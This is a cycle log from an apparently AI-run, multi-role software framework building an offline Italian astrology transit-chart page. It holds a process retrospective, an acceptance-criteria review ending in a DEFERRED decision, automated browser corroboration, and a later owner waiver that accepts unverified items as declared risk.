**4 / 5** — the multi-step structure was well-suited to this cycle and produced concrete findings a single direct build would very likely not have surfaced: the Critic's frame trap (A1), the Destroyer's `NaN → silently empty sky` (P3), and two reproducible **Must-have** defects the Builder's own tests missed (Step 9), each of which the Builder then answered in an explicit resolution table.

(Scale anchors: 5 = insights that would not have emerged without the structure; 4 = well-suited and efficient; 3 = at least one step changed the direction or found a real risk. This cycle clears 3 several times over; it falls short of 5 because the strongest findings came from *executed edge-case tests* — a discipline a disciplined single builder could also apply — and because the same-model, single-session execution reduced the independence the framework assumes, so part of the "multi-step" value is confounded.)

### Process assessment

| Step | Effectiveness | Notes |
|---|---|---|
| 1 – Coordinator | Medium | Correct frame and track; flagged the missing validation matrix as a pre-Step-7 blocker early (good). The cognitive-diversity note is present but only fires on "substantial agreement", which never triggered, so it did not catch the real independence problem (see below). |
| 2 – Product Owner | High | 61 acceptance criteria with Must/Should/Nice separation, a real content-vs-rendering split, and a UX Coherence block that generated concrete ACs. Assumptions A2 ("no runtime network"), A9 (0.1° tolerance) and A11 (Placidus) drove most of the later work. |
| 3 – Architect | High | The decisive step: rejected the Standish/JPL-elements class on **evidence** (JPL's own published Jupiter/Saturn errors, not effort), and found the glyph-emoji trap, the polar Asc/MC convention gap, the corrected ±7.6° Moon figure, and the shared-`file://` origin. This is where the solution's shape was actually decided. |
| 4 – Explorer | Medium-High | Genuinely different premises (Alt 1/4/5/6 do not restate Approach A). Its Alt 2 (radial lanes) and Alt 3 (numbered discs) were **adopted** and shipped; Alt 5/6/8 were correctly deferred. Value delivered, but most alternatives were rightly rejected as scope, so the step's net contribution is two mitigations. |
| 5 – Critic | High | Found the highest-severity process risk of the cycle: **A1**, the J2000 smoke test that is blind to a ~1.4° wrong-ecliptic-frame bug (14× outside tolerance). Also A2 (truncation vs rounding), A4 (conflating blocked *automation* with blocked *inspection*, which had left a Must-have AC framed as unverifiable), A5 (SVG + Firefox glyph gap). Compensated for single-model risk with its own measurements. |
| 6 – Destroyer | High | Found **P3** (`NaN <= orb` is `false` ⇒ a poisoned/unavailable longitude renders as a *plausible empty* chart — a silent Art. 17 violation the Critic did **not** find) and **P5** (attribute-context injection runs under `'unsafe-inline'`). Re-verified the shared-`file://` finding. This step demonstrably added what the predecessor missed, which is the whole point of running it. |
| 7 – Builder | High | Executed a real Self-Test Log with observed output and answered **every** Critic and Destroyer finding in resolution tables (A1/A2/A10/A11/P2/P3/P5/P7 "Resolved"; A3/P9 honestly deferred). Confidence stated Medium where DOM/Firefox were unverified — honest. |
| 8 – Optimizer | Medium | Removals were marginal (−707 B, six dead symbols), but it also surfaced the malformed-`#asof` `URIError` as a proposal — which Step 9 then confirmed as a Must-have failure. The step added value outside its "simplify" mandate. |
| 9 – Scientist | High | The strongest step. Re-ran the Builder's suites itself, ran a 20,000-instant dense sweep vs Swiss (closing Critic A3(b)), added a third independent anchor (Meeus worked examples, closing A3(a)), and found **two reproducible Must-have defects** the Builder's tests missed (manual path `TypeError`; malformed `#asof` `URIError`). Then re-verified the fixes without trusting the report. |
| 10 – Librarian | High | Created the instance's first real memory set and its **first NRC**; stated its one judgement call (metrics status) openly and refused to fabricate reputation scores. |

### Process observations (which steps changed direction / added little)

- **Changed direction or found real risk:** Step 3 (ephemeris class rejected on evidence; four traps found), Step 5 (A1 frame trap, A4 verification-conflation), Step 6 (P3 silent-failure — uniquely its own), Step 9 (two Must-have defects). Step 4 supplied two adaptations that shipped; Step 8 surfaced the `#asof` bug.
- **Added least:** Step 8's *stated* output (−707 B of dead code) is close to cosmetic; its real contribution was incidental. The Coordinator's early framing was thin but is a required step. No step was pure theatre — every step's output is referenced by a later step.
- **Redundancy worth naming:** the UX Coherence Check ran effectively three times (Steps 2, 3, 5, as the protocol requires), producing largely overlapping findings; and several Destroyer items (P1, P15) restate Architect/Critic items with hardening added. The step-to-step information *gain* is real but unevenly distributed.

### Did the multi-step structure add value over a single direct build? (single model; Steps 4 and 6 run as instructed)

**Yes, with a caveat — and one of the three example findings you cited does not hold as stated.**
- **Holds — Critic A1 (frame trap).** A single build would almost certainly have been smoke-tested at J2000, exactly where `Rotation_EQJ_ECT` and `Rotation_EQJ_ECL` coincide (±0.0039°). A wrong rotation is **−1.3918° at 1900** and **+1.40° at 2100** — 14× outside 0.1° and outside every orb — yet the J2000 test would have shown "0.001°, looks fine". The Builder then wrote an epoch-diverse test that pinned it. This finding exists *because* a separate Critic with an adversarial brief examined the verification **method**, not the code.
- **Holds — Destroyer P3 (silent-failure class).** `NaN <= orb` is `false`, so a poisoned or unavailable longitude yields a chart that is *empty and self-consistent* — the wheel and table agree on "no transits". The Critic missed this; the Destroyer found it by executing edge cases. The Builder turned it into a visible error (`status:'error'`). This is the clearest proof that Step 6 was not redundant with Step 5.
- **Holds — Scientist's two Must-have defects.** The manual-coordinates path (`persist` reads `b.manual.lat`, which no caller sets) and the malformed-`#asof` `URIError` both **passed the Builder's own suites** (36/6/9 PASS) and failed only under an independent verifier exercising different inputs. The Builder's self-tests were biased toward the paths it had built; the Scientist's were not. This is the value the protocol claims, and here it materialised concretely.
- **Does not hold as stated — "the Destroyer's shared-`file://` storage finding."** The shared-`file://` origin (localStorage readable by any other local page) was found by the **Architect at Step 3** (with a [RAN] write-in-A / read-in-B experiment); the Destroyer only **re-verified and escalated** it to P1. This is itself a process signal: two steps spent effort on a fact the first had already established — evidence of *diminishing* independence, not of added value. I record it because honesty about the example matters more than a tidy narrative.
- **Caveat.** Steps 3–6 ran on the same model in the same session, and the Destroyer *read Step 5* ("so as not to duplicate it"). That is coordination, not independence: it reduces the chance of *redundant* critique but also biases the adversarial pass toward the predecessor's framing. The step-to-step *functional* separation held (each role's brief and output shape differ, and each produced findings the previous did not); the *epistemic* separation did not.

### What the cycle got wrong in process terms

1. **Execution model violated the AGENTS.md prescription.** `AGENTS.md` is explicit: "Each of the 12 operational steps runs in a **separate session**. Between steps, the session ends." This cycle ran **Steps 1–10 non-interactively inside a single session** via subagents (this Step 11 is itself such a subagent). The framework's claimed independence — a fresh context per role, unable to see the predecessor's working — did not hold. Consequences: (a) the Critic's and Destroyer's inputs necessarily included the predecessors' full text; (b) that same session also carried the operator decisions (D1–D6, the D5 revision) into the middle of the step stream, so the one-step-per-session boundary was porous; (c) the single context plausibly *helped* quality (each step built precisely on the last, as the Builder's resolution tables show) while *weakening* the adversarial guarantee. The framework assumes an independence it did not have; that should be stated rather than assumed.
2. **A de-facto Builder re-fix loop ran inside Step 9, unnamed by the protocol.** Step 9 returned two defects to the Builder and re-verified; the protocol names re-activation only for the Explorer (deadlock) and DEFERRED for `PENDING_HUMAN`. The loop worked well here, but it is not in the protocol, so its rigor (re-verify without trusting the report) was *invented ad hoc* rather than required.
3. **The environment capped verification, and the cycle knew it but could not fix it.** DevTools remote debugging disabled by policy and Firefox absent left AC-01 (Firefox leg), AC-02, AC-19, AC-38, AC-39, AC-47, AC-51, AC-57, AC-58 (Firefox leg) and AC-61 at `PENDING_HUMAN`. This is the *right* outcome (none was falsely marked VERIFIED), and Step 1 flagged the missing validation matrix early — good. But it also means the cycle will close **DEFERRED** by environment, not by defect. **D6 remained undecided through the entire cycle** despite being raised at Step 3; a decision that gates Step 12 should have had a deadline.
4. **A Must-have was left as "unverifiable by assertion" until the Critic caught the conflation.** Step 3 treated "DevTools remote debugging is disallowed" as if all manual inspection were blocked; had the Critic (A4) not separated automation from inspection, AC-02 could have reached Step 12 as "met by static evidence" rather than `PENDING_HUMAN`. The protocol has no check that a step has *distinguished* un-automatable from un-inspectable; that was role-specific diligence.

### Knowledge reuse

- **Memory referenced:** No — `.swhouse/memory/` was empty at Step 1 (cycle 001; correctly stated as "no prior entries in this domain"). Expected for the root cycle, not a failure.
- **Patterns applied:** none from memory (none existed); a new pattern was *created* (`patterns/transit-aspect-snapshot.md`).
- **Missed opportunities:** none within memory (there was nothing to miss). Cross-cycle trend analysis is impossible at cycle 1; `metrics/summary.yaml` has `average_cycle_duration_days: null`, `knowledge_reuse_rate: null`, `evidence_rate: null` — the metrics that would make Step 11 comparative are not yet instrumented.

### Reputation nominations (recorded as observations; v0.1 voting is **suspended** in this single-model deployment)

| Operator | Step | Intervention | Proposed for scoring |
|---|---|---|---|
| SCIENTIST | 9 | Found two reproducible Must-have defects (`AC-10` manual path; `AC-03` malformed `#asof`) that the Builder's own suites missed; re-verified the fixes independently. | no (informational only) |
| CRITIC | 5 | A1: identified that the sole in-browser smoke test is blind to a ~1.4° wrong-frame bug; also A4 (verification conflation). | no (informational only) |
| DESTROYER | 6 | P3: identified the `NaN → silently empty chart` class (unique to this step); P5 (injection under the CSP). | no (informational only) |
| ARCHITECT | 3 | Rejected the Standish/JPL-element class on published evidence; found the glyph-emoji, polar, and shared-`file://` traps. | no (informational only) |
| OPTIMIZER | 8 | Surfaced the malformed-`#asof` `URIError` as a proposal that Step 9 later confirmed as a Must-have failure. | no (informational only) |

Per `protocols/reputation.md`, in a single-model deployment there are no eligible independent voters and self-voting is prohibited, so **no v0.1 vote is cast** and `reputation/scores.yaml` stays empty — which Step 10 correctly did. The **Cycle Quality Score (v0.2)** above is the active record for this cycle.

### Process improvement proposals

- **P1 — Name the "Step 9 → Builder fix → Step 9 re-verify" loop in the protocol.** The protocol should define a bounded *verification-fix loop*: when Step 9 finds a reproducible Must-have defect that is a local fix, control returns to the Builder for that fix and then to the Scientist to re-verify *the specific defect, without trust*, mirroring the Explorer re-activation cap (max 2). This cycle did exactly this informally; making it explicit would require the re-verification behaviour (re-derive, don't trust the report) that was here invented ad hoc. **Requires:** Article 11 process (`operational-cycle.md` amendment).
- **P2 — Require an explicit session-isolation declaration (or its absence) at Step 11.** In single-model deployments the framework *assumes* session isolation between steps; this cycle ran all steps in one session, weakening the adversarial guarantee Steps 5–6 provide. Proposal: Steps 5 and 6 must declare whether they saw the predecessor's raw text, and the Step 1 diversity check should fire on **any** such coordination, not only on "substantial agreement". **Requires:** Article 11 process (amendment to Step 1's diversity note and Steps 5–6 output format) — a `type: rule-evolution` cycle, not an inline change.
- **P3 — Deduplicate mandatory standing checks.** The UX Coherence Check ran in Steps 2, 3 and 5 with overlapping findings, and several Destroyer items restate Architect/Critic items. Proposal: a mandatory check already produced may be *referenced* (with any **new** findings) rather than reproduced, provided each step states explicitly what it added. **Requires:** no process change needed — a Step 11 recommendation to be adopted by convention, or folded into P2's amendment if a constitutional document is touched.
- **P4 — Give a blocking-undecided operator question a deadline.** D6 (enable automation vs accept `PENDING_HUMAN`) was raised at Step 3, left undecided at Step 7, still open at Step 9, and it is what forces Step 12 to DEFER. Proposal: an operator decision that gates a later step gets an explicit "decide by Step N or the default applies" note in the Coordinator's record. **Requires:** no process change needed if the Coordinator adopts it; a Step 11 recommendation.

If any of P1–P4 is adopted, the adopting party should open a `type: rule-evolution` cycle rather than editing the protocol inline, per Article 11. **I am proposing, not implementing** — I have modified no protocol and no other file.

### Overall process verdict

**This cycle's protocol effectiveness:** **High** (two roles found real, reproducible defects the others missed; the Builder answered every finding in writing; nothing was falsely marked verified).
**Trend vs. prior cycles:** **N/A — this is cycle 001** (`metrics/summary.yaml`: `total_cycles: 1`; all rates `null`). No comparison is possible; the metrics needed for trend analysis (cycle duration, revision count, escalation rate, reuse rate) are not yet instrumented. The two most useful metrics to start capturing next cycle are **revisions/returns per cycle** (this cycle: one Step 9 → Builder → Step 9 JS loop, two defects) and **`PENDING_HUMAN` count at Step 12** (this cycle: ten criteria with a remaining human-only leg).

### Next step

Step 12 — ARBITER, in a new session. This step appended only this section to `.swhouse/cycles/current.md`; it did not start Step 12, did not close the cycle, did not commit to git, and modified no other file. **ESCALATION TO OWNER** is *not* raised: no Critical finding is unresolved within the cycle and the Arbiter can decide (the protocol points to **DEFERRED**, not ESCALATED).

## Step 12 — Arbiter

[ARBITER]: Final decision for cycle 001. I read Step 1, Steps 2–11 in full (A1–A13, AC-01…AC-61, the two UX Coherence Checks, D1–D6 and the D5 revision, Critic A1–A12/M1–M6, Destroyer P1–P15 and its seven conditions, the Builder's Self-Test Log, the Optimizer's removals, both Scientist passes including the Step 9 re-verification, and the Librarian's close checklist), `agents/12-arbiter.md`, the Step 12 section and its **Constraints on ACCEPTED** in `protocols/operational-cycle.md`, and `memory/validation/validation_matrix.md`. I verify the Step-2 acceptance criteria against the Step 7–9 evidence; I do not design, implement, or alter the problem.

**Decision:** DEFERRED

### Acceptance criteria review

Statuses: **Met** = Step 9–verified (or Builder-verified and independently consistent); **Partial** = core verified but a named clause/leg is unverified; **PENDING_HUMAN** = un-automatable target with a named human owner; **Not met** = reproduced failure.

| Criterion | Status | Notes |
|-----------|--------|-------|
| AC-01 | Partial | Single file opens by double-click in Edge/Chrome; **Firefox leg PENDING_HUMAN** (T9). |
| AC-02 | PENDING_HUMAN | Static surface clean (9/9 static tests); netlog inconclusive and DevTools remote debugging disabled by policy → no positive network-log proof (T5). |
| AC-03 | Met | Edge/Chrome VERIFIED post-fix incl. the ~646 s idle run (Step 9 claims 22, 25; re-verification). Firefox leg tracked under T6 (PENDING_HUMAN). |
| AC-04 | Met | Italian sign/body/aspect/point names present in DOM and screenshots (Builder self-test; Step 9 claim 20). |
| AC-05 | Met | Symbolic/traditional, not-predictions notice present (Builder; static check). |
| AC-06 | Met | Form asks only date/time/place; no derived field (Builder form review). |
| AC-07 | Met | Nothing defaulted silently; chart withheld until all fields valid (Builder). |
| AC-08 | Met | Current transit instant read from the device clock (Builder; AC-20 path). |
| AC-09 | Partial | 121 rows, every zone/coordinate validated vs GeoNames/tz-lookup (claim 23); **coverage is below "all Italian provincial capitals"** — operator item open. |
| AC-10 | Met | Manual lat/lon + IANA-zone path re-verified fixed: no TypeError, chart 13/13 (Step 9 re-verification, defect 1). |
| AC-11 | Met | "Dati interpretati" block rendered (Builder; Step 9 claims 8–9). |
| AC-12 | Met | Visible latitude/longitude/date messages, chart not drawn (claim 8). |
| AC-13 | Met | Out-of-range date rejected visibly with the range (claim 8). |
| AC-14 | Met | DST gap rejected / ambiguity warned naming both offsets (claim 8). |
| AC-15 | Met | Placidus `undefined` at 69.65°N with visible reason; planets/aspects still shown (claim 7). |
| AC-16 | Partial | Implemented and visible in code; not individually exercised in the browser (Step 9 "Claims not verified"). |
| AC-17 | Met | Unknown time → no Asc/MC/houses, natal Moon excluded, transits still shown (claim 9). |
| AC-18 | Met | Inputs-only `localStorage` + visible erase control; Builder-tested (not re-run by Step 9). |
| AC-19 | PENDING_HUMAN | Needs a first-time person with a stopwatch (T11). |
| AC-20 | Met | Transit instant shown local and UTC (Builder; clock-failure path per AC-40). |
| AC-21 | Met | Tropical/geocentric/of-date frame named; frame pinned by the epoch-diverse test (claim 4, Critic A1). |
| AC-22 | Met | ≤0.1° vs Horizons at 75 instants; worst 0.0236° (Moon @2100-12-31) = 4.2× inside (claim 1). |
| AC-23 | Met | 4 AC-23 instants + run instant, ≥50 total; both references recorded with query/scale/date (claim 1). |
| AC-24 | Met | 2 natal charts incl. a DST offset; worst 0.0091° (claim 5). |
| AC-25 | Met | Asc/MC at Roma/Sydney(33.9°S)/Reykjavík(64.1°N); max Asc 0.0004°, MC 0.0005° (claim 6). |
| AC-26 | Met | Cusps max 0.0005°; system name shown; polar suppressed per D3 (claim 6). |
| AC-27 | Met | Arcminutes floored; boundaries 29.999/30.000/359.999/0 pinned (claim 13). |
| AC-28 | Met | Wrap-around, exact-limit active, just-beyond inactive (claim 13). |
| AC-29 | Met | Fixture set equals the expected set (claim 13). |
| AC-30 | Met | Displayed orb equals |separation−angle|; orb table visible (claim 13). |
| AC-31 | Met | 10/10 vs Swiss; Sun/Moon never retrograde (claim 10). |
| AC-32 | Met | 600/600 triples non-empty, all three slots, unique (claim 12). |
| AC-33 | Met | Traceable to the named source (`wikipedia-en-astrology`); traceability, not correctness — A13 (claim 12). |
| AC-34 | Met | 13/13 applying/separating vs Swiss (claim 11). |
| AC-35 | Met | 30 s timer chain advanced the instant and re-rendered, no action (claim 17; real-clock cadence not separately watched). |
| AC-36 | Met | An orb-boundary transit appears/disappears in **both** containers (claim 18). |
| AC-37 | Met | Valid instant flagged + rendered; malformed/out-of-range rejected with a visible notice, page stays live — post-fix (claim 19; re-verification, defect 2). |
| AC-38 | PENDING_HUMAN | Tab-visible recalc needs a real visibility change, no driver (T8). |
| AC-39 | PENDING_HUMAN | Refresh preserves selection/scroll/form — needs a driver or human (T8). |
| AC-40 | Met | Failure → visible banner/stale overlay; NaN longitude → `status:'error'`, never an empty sky (claim 24). |
| AC-41 | Met | "Nessun transito attivo" + `data-empty="true"` in both containers (claim 15). |
| AC-42 | Met | One row per transit with body/aspect/point/orb/description (claims 14, 18). |
| AC-43 | Met | Sign+degree, retrograde, applying/separating, natal house shown (Builder; claims). |
| AC-44 | Met | Ascending-orb order, deterministic, identical across calls (claim 13). |
| AC-45 | Met | ≤0.5° row emphasised (Builder screenshot, 1280×1500). |
| AC-46 | Met | Natal and transiting position list available (Builder). |
| AC-47 | PENDING_HUMAN | Row→line+glyph highlight, description panel, Esc clears — needs a driver or human (T8). |
| AC-48 | Met | 12 signs in order, Asc at 9 o'clock, cusps drawn (Builder screenshot). |
| AC-49 | Met | Marker angle error 0.000° on the rendered output; distinct rings + legend (claim 16). |
| AC-50 | Met | Aspect lines styled by aspect; no line when inactive (Builder; AC-54 set identity). |
| AC-51 | PENDING_HUMAN | Line/glyph→highlight + same description — needs a driver or human (T8). |
| AC-52 | Met | Legend for glyphs, line styles, natal/transit rings (Builder screenshot). |
| AC-53 | Met | ≤0.5° emphasised in the diagram with the AC-45 threshold (Builder). |
| AC-54 | Partial | Diagram set == table set, same orbs/descriptions, at 4 instants **and** the empty case (claims 14, 15); **the "10 consecutive refreshes" clause was not executed** (covered structurally). |
| AC-55 | Met | Both views render from one immutable Snapshot with one timestamp (claim 14). |
| AC-56 | Met | No horizontal page scroll at 1280×720; wheel fits (Builder/Step 9 screenshot). |
| AC-57 | PENDING_HUMAN | True 360×640 not creatable headless (T7). |
| AC-58 | Partial | Edge/Chrome VERIFIED (60×U+FE0E, 0×U+FE0F, `font-variant-emoji:text`, text rendering); **Firefox leg PENDING_HUMAN** (claim 20; T9). |
| AC-59 | Met | 0 pairwise `getBBox` overlaps on a ≥4-body cluster (claim 16). |
| AC-60 | Met | Minimum contrast 5.74:1, all 14 pairs ≥ 4.5:1 (claim 21). |
| AC-61 | PENDING_HUMAN | First-render time and no-flicker need a human (T7). |

**Tally:** Met 48 · Not met 0 · Partial 5 · PENDING_HUMAN 8 (61 total).

### Evidence assessment

**Confidence in solution:** **High** on everything the Scientist could execute — ephemeris accuracy, houses, time resolution, aspects, descriptions, consistency and rendering in Edge/Chrome all pass, and the two reproduced Must-have defects are fixed. **Medium overall**, because nine criteria still carry an unverified human-only leg and the deliverable is therefore provisional under Article 16.

**Evidence quality:** Strong and adversarial. Step 9 did not trust the Builder's report: it re-ran the 36/6/9 core/ephemeris/static suites itself, ran a **20,000-instant dense sweep** against Swiss Ephemeris (closing Critic A3(b); worst 0.00585°), added a **third independent anchor** (two Meeus worked examples, closing A3(a); 0.003–0.004°), and **found two reproducible Must-have defects that the Builder's own passing suites missed** (manual-coordinates `TypeError`; malformed-`#asof` `URIError`). It then re-verified the fixes by re-deriving them from the current artefact. The independence limits are stated honestly: Horizons and Moshier share JPL ancestry (mitigated by the Meeus anchor), and the remaining gaps are genuinely **un-automatable** (DevTools remote debugging disabled by policy, Firefox absent, human timing) rather than un-inspected — the Critic's A4 deliberately forced that distinction. The one coverage caveat is that AC-02's proof rests on a static surface plus an inconclusive netlog, not on a network log.

### Rationale

The solution's correctness core is verified to a high standard: AC-22 is met with the worst error **0.0236°** (Moon at the 2100 edge, a ΔT effect) against live JPL Horizons and **0.00585°** against Swiss Ephemeris over 20,000 dense instants, houses match to ≤0.0005°, and the two Must-have defects returned at Step 9 (AC-10 manual path, AC-37/AC-03 malformed `#asof`) are **genuinely fixed and independently re-verified with no regression** (Step 9 re-verification). However, the protocol's Constraint on ACCEPTED is explicit: **if Step 9 contains any `PENDING_HUMAN` target, the Arbiter must issue DEFERRED, not ACCEPTED**, and the Step 9 matrix and the re-verification still leave **eight criteria** as `PENDING_HUMAN` — AC-02 (zero network), AC-01/AC-58 (Firefox), AC-19, AC-38, AC-39, AC-47, AC-51, AC-57, AC-61 — plus the AC-54 "10 consecutive refreshes" clause, several of which are **Must-have** (AC-02, AC-01, AC-58). These are un-automatable on this machine only because D6 (enable automation vs accept `PENDING_HUMAN`) was raised at Step 3 and **left undecided through the whole cycle**, with the operator named as owner (Steps 3/7/9); the correct response is therefore not to reject a sound deliverable but to defer it until a human records the verifications. Nothing was falsely marked verified at any step — the environment capped verification, and the cycle reported that honestly — so the deferral is by environment, not by defect, and no Critical finding is unresolved.

### Re-evaluation condition (if DEFERRED)

**Target (what must be resolved):** every `PENDING_HUMAN` entry in the Step 9 matrix — **AC-02/T5** (zero network), **AC-01 & AC-58/T9** (Firefox), **AC-19/T11** (first-use timing), **AC-38, AC-39, AC-47, AC-51/T8** (interaction), **AC-57 and AC-61/T7** (true 360×640; first-render time/flicker), and the **AC-54 "10 consecutive refreshes" clause**. These are tracked as `NRC-H-001 … NRC-H-005` in `memory/validation/non_regression_checklist.md`.

**Verification commands / procedure:**
- *AC-02 (T5):* open `transiti.html` by double-click in Edge and Chrome → F12 → **Network** → clear → `Ctrl+R` → expected: the only entry is the document itself and no further request; then disable the network adapter and confirm every feature still works. (Do **not** mark VERIFIED from `--log-net-log`.)
- *AC-01/AC-58 (T9):* open the file in **current Firefox** on any machine that has it: no console errors; sign/body glyphs render as text (the wheel's Latin sign names are the guaranteed fallback), not coloured emoji; record a screenshot.
- *AC-19 (T11):* a person who has not used the page enters birth data and reaches the first chart in < 120 s, timed with a stopwatch.
- *AC-38 (T8):* switch away for > 30 s and return; "ultimo aggiornamento" and the instant jump to now within ~2 s.
- *AC-39/AC-47/AC-51 (T8):* click a table row → the matching aspect line and both glyphs highlight, others de-emphasise, and the description panel shows the same text as the row; click a wheel line/glyph → the matching row highlights; press Esc → highlight clears; scroll the table, wait one refresh (30 s), confirm the scroll position and selection are preserved while the transit is active and cleared with a message if it has left its orb.
- *AC-57 (T7):* DevTools device toolbar at 360×640 → no horizontal page scroll; the table scrolls inside its container.
- *AC-54 clause:* watch the seeded page ~5 minutes and run `node tests/browser/parse_dom.mjs <dom>` on two captures; the wheel and table id sets must be identical each time.
- *AC-61 (T7):* submit the form and confirm the wheel appears well under 2 s and a refresh does not flicker or shift unchanged elements.

**Human owner:** the **operator** (the named owner throughout Steps 3, 7 and 9; D6 is the operator's undecided decision).

**Method for recording confirmation:** per the protocol's *PENDING_HUMAN resolution*, append a `## Human Verification — [YYYY-MM-DD]` block to the archived cycle file naming **Performed by / Target / Result (VERIFIED | FAILED) / Notes**; then update `memory/validation/validation_matrix.md` (T5/T7/T8/T9/T11 statuses) and the `NRC-H-001…H-005` statuses to ✅ VERIFIED. A **FAILED** result returns that target to the Builder with a targeted Step 9 re-verification, not to a redesign.

**Re-opening mechanism:** when the operator records those confirmations, the **COORDINATOR** re-opens cycle 001 (move the file back from `cycles/archive/` to `cycles/current.md` with `status: open`, or open a short cycle 002 whose sole scope is "record the cycle-001 human verifications and update the matrix/NRC"). Once no target in the matrix is `PENDING_HUMAN`, the **ARBITER** issues the final **ACCEPTED** (or ACCEPTED WITH CONDITIONS if new findings appear). This mechanism is what makes the DEFERRED a deferral and not an abandonment.

### Close-checklist confirmation

Step 10's close checklist is present and complete: `.swhouse/metrics/summary.yaml` updated, four memory entries + the first NRC created, failures logged in `memory/errors/`, the validation matrix updated, documentation handled (gaps recorded, not fabricated), the staleness check run, and the NRC H→A review performed — every box is checked or explicitly explained (no unchecked item). This satisfies the Step 12 constraint that the Arbiter may not decide against an absent or incomplete checklist.

---
*Cycle 001 closed by ARBITER — 2026-11-15*

## Post-close automated corroboration — 2026-11-15

[COORDINATOR]: Added after the close, at the operator's request for help with the
manual tests. These are **automated** results (headless Edge 157.0.4341.60 and Chrome
157.0.8103.51, `--allow-file-access-from-files --virtual-time-budget`), **not** the human
verification the DEFERRED condition requires. They strengthen but do not resolve the
`PENDING_HUMAN` targets; the official condition still needs the operator.

Harnesses added (not part of the deliverable):

- `tests/browser/interaction_harness.html` — drives the page in an iframe and reports:
  `rows=13 lines=13 AC54_setsIdentical=true`, `AC47_rowSelected=true`,
  `AC51_lineSelected=true`, `AC51_panelVisible=true`, `AC51_panelTextEqualsRow=true`,
  `AC39_selectionPersistsOnRerender=true`, `AC51_wheelClickSelectsRow=true`,
  `AC47_escapeClears=true`, `AC57_360_scrollWidth=345 clientWidth=345`,
  `AC57_noHorizontalOverflow=true`. **verdict=PASS in Edge and Chrome.** Covers AC-47,
  AC-51, AC-39, AC-57 (and re-confirms AC-54).
- `tests/browser/network_harness.html` — reads the page's own
  `performance.getEntriesByType('resource')`: **0 entries** with a chart rendered
  (`transitRows=13`), `redirectCount=0`, in Edge and Chrome. This is the page-attributable
  form of the AC-02 network proof (the raw `--log-net-log` capture contains only
  browser-internal traffic: telemetry, extension updates, Office policies — none
  page-initiated).
- `tests/browser/MANUAL_TESTS.md` — the runbook for the remaining human steps
  (H-001…H-006), each with exact steps, expected result and where to record it.

Consequence: AC-02, AC-47, AC-51, AC-39 and AC-57 now have strong automated evidence, but
per `protocols/operational-cycle.md` they become VERIFIED only when the operator records a
`## Human Verification — [date]` block. The remaining human-only items are H-003 (Firefox)
and H-004 (first-use timing), which no automation on this machine can cover.


---

## Owner Resolution — 2026-12-07 (Owner waiver)

**Authority.** Owner order in session 2026-12-07: *"concludere i cicli pendenti"*. Method:
`software-house-ai/protocols/operational-cycle.md` § *PENDING_HUMAN resolution*, adapted — the Owner
exercises his authority to **accept the declared risk** instead of an interactive verification.
Precedent: cycle 024 (`accepted-by-owner-waiver`); NRC-H-013 was already waived by the Owner on
2026-12-07.

**Result: ACCEPTED BY OWNER WAIVER.** The `PENDING_HUMAN` targets below are accepted as declared
risk. They are **not** recorded as VERIFIED: the entries stay open in
`memory/validation/non_regression_checklist.md` and `memory/validation/validation_matrix.md`, marked
as *waived* rather than resolved. Header set to `status: closed` /
`decision: accepted-by-owner-waiver`.

**Targets covered by the waiver (declared, not verified):**
- AC-02 zero network (matrix T5 / NRC-H-001) — automated corroboration already on record (static
  surface clean 9/9; netlog inconclusive).
- AC-47 / AC-51 / AC-39 selection interactions (matrix T8 / NRC-H-002) — DOM/handler level verified
  in cycles 001-002.
- AC-01 / AC-58 Firefox glyphs (matrix T9 / NRC-H-003).
- AC-19 first-use timing (matrix T11 / NRC-H-004).
- AC-57 true 360x640 viewport (matrix T7 / NRC-H-005).
- AC-03 Firefox leg and the AC-54 "10 consecutive refreshes" clause.

Note: Playwright + Firefox/WebKit/Chromium are installed on this machine as of cycle 027, so a
future automated re-verification of several of these is now possible; the Owner chose the waiver for
this closure rather than deferring to that path.

*Recorded by: COORDINATOR / LIBRARIAN, backlog closure 2026-12-07 — 2026-12-07.*
